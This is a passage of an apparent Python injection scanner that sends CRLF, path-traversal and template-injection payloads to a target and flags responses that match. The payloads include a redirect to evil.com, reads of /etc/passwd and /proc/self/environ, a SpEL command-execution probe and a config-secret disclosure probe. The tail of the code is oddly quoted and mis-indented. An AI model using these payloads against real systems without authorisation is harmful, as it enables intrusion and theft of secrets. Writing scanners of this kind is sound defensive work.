                "label": "CRLF - Security Header Injection",
                "detect_in_response": re.compile(r"X-XSS-Protection.*0", re.IGNORECASE),
                "severity": "medium"
            },
            {
                "payload": "%0D%0A%0D%0A%3Ch1%3ECRLF_INJECTED%3C/h1%3E",
                "label": "CRLF - Body Injection (HTML after blank line)",
                "detect_in_response": re.compile(r"CRLF_INJECTED", re.IGNORECASE),
                "severity": "critical"
            },
            {
                "payload": "%0D%0AStatus:%20302%20Found%0D%0ALocation:%20http://evil.com",
                "label": "CRLF - HTTP Response Splitting / Redirect",
                "detect_in_response": re.compile(r"evil\.com|Location.*evil", re.IGNORECASE),
                "severity": "critical"
            }
        ]

        async with aiohttp.ClientSession() as session:
            for param in param_names:
                for payload_info in crlf_payloads:
                    payload_value = payload_info["payload"]
                    label = payload_info["label"]
                    severity = payload_info["severity"]
                    detector = payload_info["detect_in_response"]
                    test_url = f"{self.base_url}?{param}={payload_value}"

                    try:
                        async with session.get(
                            test_url,
                            timeout=aiohttp.ClientTimeout(total=10)
                        ) as resp:
                            response_text = await resp.text()

                            # Also check headers for injected content
                            all_headers = ""
                            for h_name, h_value in resp.headers.items():
                                all_headers += f"{h_name}: {h_value}\n"

                            combined = all_headers + "\n" + response_text

                            if detector.search(combined):
                                findings.append({
                                    "title": f"CRLF / Header Injection Detected ({label})",
                                    "severity": severity,
                                    "detail": (
                                        f"Parameter '{param}' with CRLF-encoded payload injected header/body content. "
                                        f"The server returned status {resp.status} and the response matched expected "
                                        f"injection indicators."
                                    ),
                                    "explanation": (
                                        "You are vulnerable because user input containing carriage return (%0D) and "
                                        "line feed (%0A) characters is not properly sanitized before being included in "
                                        "HTTP headers or responses. An attacker can inject arbitrary HTTP headers, split "
                                        "responses, cache poison, or inject HTML/JavaScript into the response body."
                                    )
                                })

                    except Exception:
                        pass

        return findings


    # ────────────────────────────────────────────────
    #  Sub-Test 8: Path / Directory Traversal Injection
    #  Tests for ../ sequences that escape intended directories
    # ────────────────────────────────────────────────
    async def _check_path_traversal_injection(self) -> List[Dict]:
        findings = []
        param_names = ["file", "path", "dir", "folder", "document", "page", "resource", "include"]

        traversal_payloads = [
            {
                "payload": "../../../etc/passwd",
                "label": "Linux Path Traversal (/etc/passwd)",
                "detect_in_response": re.compile(
                    r"(root:x:0:|nobody:x:|daemon:x:|bin:x:)",
                    re.IGNORECASE
                ),
                "severity": "critical"
            },
            {
                "payload": "..\\..\\..\\windows\\win.ini",
                "label": "Windows Path Traversal (win.ini)",
                "detect_in_response": re.compile(
                    r"(\[extensions\]|\[fonts\]|\.ini|windows)",
                    re.IGNORECASE
                ),
                "severity": "critical"
            },
            {
                "payload": "../../../etc/hostname",
                "label": "Linux Path Traversal (/etc/hostname)",
                "detect_in_response": re.compile(
                    r"^[a-zA-Z0-9][a-zA-Z0-9.-]+$",
                    re.IGNORECASE
                ),
                "severity": "high"
            },
            {
                "payload": "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                "label": "URL-Encoded Path Traversal (/etc/passwd)",
                "detect_in_response": re.compile(
                    r"(root:x:0:|nobody:x:|daemon:x:)",
                    re.IGNORECASE
                ),
                "severity": "critical"
            },
            {
                "payload": "..%2f..%2f..%2fetc%2fpasswd",
                "label": "Mixed Encoding Path Traversal",
                "detect_in_response": re.compile(
                    r"(root:x:0:|nobody:x:|daemon:x:)",
                    re.IGNORECASE
                ),
                "severity": "high"
            },
            {
                "payload": "....//....//....//etc/passwd",
                "label": "Double Dot-Slash Traversal (Filter Bypass)",
                "detect_in_response": re.compile(
                    r"(root:x:0:|nobody:x:|daemon:x:)",
                    re.IGNORECASE
                ),
                "severity": "high"
            },
            {
                "payload": "%252e%252e%252f%252e%252e%252fetc%252fpasswd",
                "label": "Double URL-Encoded Traversal (Filter Bypass)",
                "detect_in_response": re.compile(
                    r"(root:x:0:|nobody:x:|daemon:x:)",
                    re.IGNORECASE
                ),
                "severity": "high"
            },
            {
                "payload": "/proc/self/environ",
                "label": "Linux /proc/self/environ Read",
                "detect_in_response": re.compile(
                    r"(PATH=|HOME=|USER=|LANG=)",
                    re.IGNORECASE
                ),
                "severity": "high"
            }
        ]

        async with aiohttp.ClientSession() as session:
            for param in param_names:
                for payload_info in traversal_payloads:
                    payload_value = payload_info["payload"]
                    label = payload_info["label"]
                    severity = payload_info["severity"]
                    detector = payload_info["detect_in_response"]
                    test_url = f"{self.base_url}?{param}={payload_value}"

                    try:
                        async with session.get(
                            test_url,
                            timeout=aiohttp.ClientTimeout(total=10)
                        ) as resp:
                            response_text = await resp.text()

                            if detector.search(response_text):
                                findings.append({
                                    "title": f"Path Traversal Detected ({label})",
                                    "severity": severity,
                                    "detail": (
                                        f"Parameter '{param}' with payload '{payload_value}' exposed file contents "
                                        f"outside the expected directory. The server returned status {resp.status} and "
                                        f"the response matched known file content patterns."
                                    ),
                                    "explanation": ("You are vulnerable because user-supplied input is used to construct file paths "
                                                    "without proper validation or canonicalization. An attacker can traverse directory "
                                                    "boundaries using '../' sequences (and various encoding bypasses) to read arbitrary "
                                                    "files from the server filesystem, potentially exposing sensitive configuration files, "
                                                    "source code, credentials, or system information."
                                                )
                                })

                    except Exception:
                        pass

        return findings


    # ────────────────────────────────────────────────
    #  Sub-Test 9: Expression Language / Template Injection
    #  Tests for EL, SpEL, Twig, Jinja2, and other template engines
    # ────────────────────────────────────────────────
    async def _check_expression_language_injection(self) -> List[Dict]:
        findings = []
        param_names = ["name", "id", "user", "message", "search", "q", "query", "template"]

        el_payloads = [
            # --- Java EL / SpEL ---
            {
                "payload": "${7*7}",
                "label": "Java Expression Language (EL) - Arithmetic",
                "detect_in_response": re.compile(r"\b49\b"),
                "severity": "critical"
            },
            {
                "payload": "#{7*7}",
                "label": "JSP EL - Arithmetic",
                "detect_in_response": re.compile(r"\b49\b"),
                "severity": "critical"
            },
            {
                "payload": "${T(java.lang.Runtime).getRuntime().exec('id')}",
                "label": "Java SpEL - Command Execution (exec)",
                "detect_in_response": re.compile(
                    r"(uid=\d+|gid=\d+|root|www-data|daemon)",
                    re.IGNORECASE
                ),
                "severity": "critical"
            },
            {
                "payload": "${class.getClassLoader()}",
                "label": "Java EL - ClassLoader Access",
                "detect_in_response": re.compile(
                    r"(ClassLoader|class\.loader|webapp|jar:)",
                    re.IGNORECASE
                ),
                "severity": "high"
            },

            # --- Python Jinja2 / Mako ---
            {
                "payload": "{{7*7}}",
                "label": "Jinja2 / Twig - Arithmetic Evaluation",
                "detect_in_response": re.compile(r"\b49\b"),
                "severity": "critical"
            },
            {
                "payload": "{{config.items()}}",
                "label": "Flask/Jinja2 - Config Disclosure",
                "detect_in_response": re.compile(
                    r"(SECRET_KEY|secret.*key|config|dict)",
                    re.IGNORECASE
                ),
                "severity": "critical"
            },
            {
                "payload": "{{''.class.mro()[1].subclasses()}}",
                "label": "Jinja2 - Class Subclasses Enumeration (SSTI Probe)",
                "detect_in_response": re.compile(
                    r"(\\[.*\\]|<built-in|subclasses|list at|dict at)",
                    re.IGNORECASE
                ),
                "severity": "high"
            },
            {
                "payload": "{{range(10)}}",
                "label": "Jinja2 - Python Range Function",
                "detect_in_response": re.compile(r"(range.*10|0, 1, 2|list at)", re.IGNORECASE),
                "severity": "high"
            },

            # --- Twig (PHP/Symfony) ---
            {
                "payload": "{{'test'|upper}}",
                "label": "Twig - Filter Function Test",
                "detect_in_response": re.compile(r"\bTEST\b"),
                "severity": "high"
            },
            {
                "payload": "{{dump(app)}}",
                "label": "Twig/Symfony - Debug Dump",
                "detect_in_response": re.compile(
                    r"(Symfony|ServiceContainer|Parameters|parameters:)",
                    re.IGNORECASE
                ),
                "severity": "critical"
            },

            # --- Freemarker ---
            {
                "payload": "${?7*7}",
                "label": "FreeMarker - Arithmetic Test",
                "detect_in_response": re.compile(r"\b49\b"),
                "severity": "high"
            },
            {
                "payload": "${" + "1+1}",
                "label": "FreeMarker / Generic Template - Addition",
                "detect_in_response": re.compile(r"\b2\b(?!.*\b7\b)"),
                "severity": "medium"
            },

            # --- Velocity ---
            {
                "payload": "#set($x=7*7)${x}",
                "label": "Velocity - Variable Assignment & Evaluation",
                "detect_in_response": re.compile(r"\b49\b"),
                "severity": "high"
            },

            # --- General / Other ---
            {
                "payload": "${12345}",
                "label": "Generic EL - Literal Number Reflection",
                "detect_in_response": re.compile(r"\b12345\b"),
                "severity": "medium"
            },
            {
                "payload": "<%= 7 * 7 %>",
                "label": "JSP Scriptlet Expression",
                "detect_in_response": re.compile(r"\b49\b"),
                "severity": "high"
            }
        ]

        async with aiohttp.ClientSession() as session:
            for param in param_names:
                for payload_info in el_payloads:
                    payload_value = payload_info["payload"]
                    label = payload_info["label"]
                    severity = payload_info["severity"]
                    detector = payload_info["detect_in_response"]
                    test_url = f"{self.base_url}?{param}={payload_value}"

                    try:
                        async with session.get(
                            test_url,
                            timeout=aiohttp.ClientTimeout(total=10)
                        ) as resp:
                            response_text = await resp.text()

                            if detector.search(response_text):
                                findings.append({
                                    "title": f"Expression/Template Injection Detected ({label})",
                                    "severity": severity,
                                    "detail": (
                                        f"Parameter '{param}' with payload '{payload_value}' was evaluated by a "
                                        f"template or expression engine. The server returned status {resp.status} and "
                                        f"the response contained the expected computed result."
                                    ),
                                    "explanation": (
                                        "You are vulnerable because user input is passed to a template or expression "
                                        "language engine that evaluates dynamic expressions. An attacker can inject "
                                        "expressions to read server memory, access configuration secrets, enumerate "
                                        "classes and objects, or achieve remote code execution (RCE) through chained "
                                        "method calls."
                                    )
                                })

                    except Exception:
                        pass

        return findings


    # ────────────────────────────────────────────────
    #  Risk Calculation Helper
    # ────────────────────────────────────────────────
    def _calculate_risk(self, findings: List[Dict]) -> str:
        """Determine overall risk level based on finding severities."""
        if not findings:
            return "low"

        severity_scores = {
            "critical": 4,
            "high": 3,
            "medium": 2,
            "low": 1,
            "info": 0
            }

        max_severity = max(
            (severity_scores.get(f.get("severity", "info").lower(), 0) for f in findings),
            default=0
        )

        # Count critical and high findings
        critical_count = sum(1 for f in findings if f.get("severity", "").lower() == "critical")
        high_count = sum(1 for f in findings if f.get("severity", "").lower() == "high")

        if max_severity >= 4 or critical_count >= 2:
            return "critical"
        elif max_severity >= 3 or (high_count + critical_count) >= 2:
            return "high"
        elif max_severity >= 2:
            return "medium"
        else:
            return "low"

'''
# ────────────────────────────────────────────────
#  Main Entry Point
# ────────────────────────────────────────────────
async def main():
    """Run the A05 Injection Scanner against a target."""
    import sys
    import asyncio

    # Default target or use command-line argument
    target = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080"
    if len(sys.argv) > 1:
           target = sys.argv[1]

    scanner = A05InjectionScanner(target=target)
    print(f"\n{'='*60}")
    print(f"  OWASP A05:2025 - Injection Scanner")
    print(f"  Target: {scanner.base_url}")
    print(f"{'='*60}\n")

    results = await scanner.run_scan()

    # Print summary
    print(f"\n{'─'*60}")
    print(f"  SCAN RESULTS SUMMARY")
    print(f"{'─'*60}")
    print(f"  Category : {results['category']} - {results['title']}")
    print(f"  Findings : {len(results['findings'])} issue(s)")
    print(f"  Risk Level: {results['risk_level'].upper()}")
    print(f"{'─'*60}")

    # Print individual findings grouped by severity
    if results["findings"]:
        severity_order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
        sorted_findings = sorted(
            results["findings"],
             key=lambda f: severity_order.get(f.get("severity", "info").lower(), 5)
        )

        for idx, finding in enumerate(sorted_findings, start=1):
            print(f"\n  [{idx}] {finding['title']}")
            print(f"      Severity : {finding['severity'].upper()}")
            print(f"      Detail   : {finding['detail']}")
            print(f"      Why it matters: {finding['explanation']}")

    else:
        print("\n  ✅ No injection vulnerabilities detected.")

    print(f"\n{'='*60}\n")
    return results


    if __name__ == "__main__":
        asyncio.run(main())                                 
                   '''